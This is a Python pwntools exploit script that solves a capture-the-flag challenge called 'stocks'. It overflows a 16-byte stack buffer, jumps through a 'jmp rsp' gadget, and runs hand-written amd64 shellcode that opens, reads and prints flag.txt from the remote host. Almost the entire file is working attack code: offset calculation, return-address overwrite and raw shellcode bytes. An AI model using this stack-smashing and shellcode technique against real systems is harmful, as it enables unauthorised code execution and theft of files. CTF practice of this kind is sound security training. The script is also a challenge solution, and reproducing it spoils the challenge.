#!/usr/bin/env python3
from pwn import *

HOST = "brunner-stocks-374c30b0652e57c5-global.challs.brunnerne.xyz"
PORT = 1337
BIN_PATH = "./stocks"

context.arch = "amd64"
context.os = "linux"
context.log_level = "info"

# askf() has char buf[0x10], then saved RBP[0x8], then RIP.
OFFSET = 0x10 + 0x8

# open("flag.txt", O_RDONLY); read(fd, rsp, 0x80); write(1, rsp, n); exit(0)
# Raw amd64 Linux shellcode, no pwntools assembler required.
SHELLCODE = bytes.fromhex(
    "4831c0"                      # xor rax, rax
    "50"                          # push rax, NUL terminator
    "48bb666c61672e747874"        # mov rbx, b"flag.txt"
    "53"                          # push rbx
    "4889e7"                      # mov rdi, rsp
    "31f6"                        # xor esi, esi
    "b002"                        # mov al, 2, SYS_open
    "0f05"                        # syscall
    "4889c7"                      # mov rdi, rax, fd
    "4889e6"                      # mov rsi, rsp, buffer
    "b280"                        # mov dl, 0x80
    "31c0"                        # xor eax, eax, SYS_read
    "0f05"                        # syscall
    "89c2"                        # mov edx, eax, count
    "bf01000000"                  # mov edi, 1, stdout
    "b001"                        # mov al, 1, SYS_write
    "0f05"                        # syscall
    "31ff"                        # xor edi, edi
    "b03c"                        # mov al, 60, SYS_exit
    "0f05"                        # syscall
)


def start():
    if args.LOCAL:
        exe = ELF(args.BIN or BIN_PATH, checksec=False)
        return process(exe.path)
    return remote(HOST, PORT, ssl=True, sni=HOST)


def get_jmp_rsp():
    # The remote uses the provided non-PIE binary. Prefer discovering the gadget
    # locally when ./stocks is present, otherwise fall back to the known address.
    try:
        exe = ELF(args.BIN or BIN_PATH, checksec=False)
        return next(exe.search(b"\xff\xe4"))  # jmp rsp
    except Exception:
        return 0x401597


def main():
    jmp_rsp = get_jmp_rsp()
    log.info(f"jmp rsp = {hex(jmp_rsp)}")

    payload = flat(
        b"A" * OFFSET,
        p64(jmp_rsp),
        SHELLCODE,
    )

    io = start()
    io.sendlineafter(b": ", payload)
    io.recvuntil(b"brunner{", timeout=5)
    flag_rest = io.recvuntil(b"}", timeout=5)
    print((b"brunner{" + flag_rest).decode(errors="replace"))
    io.close()


if __name__ == "__main__":
    main()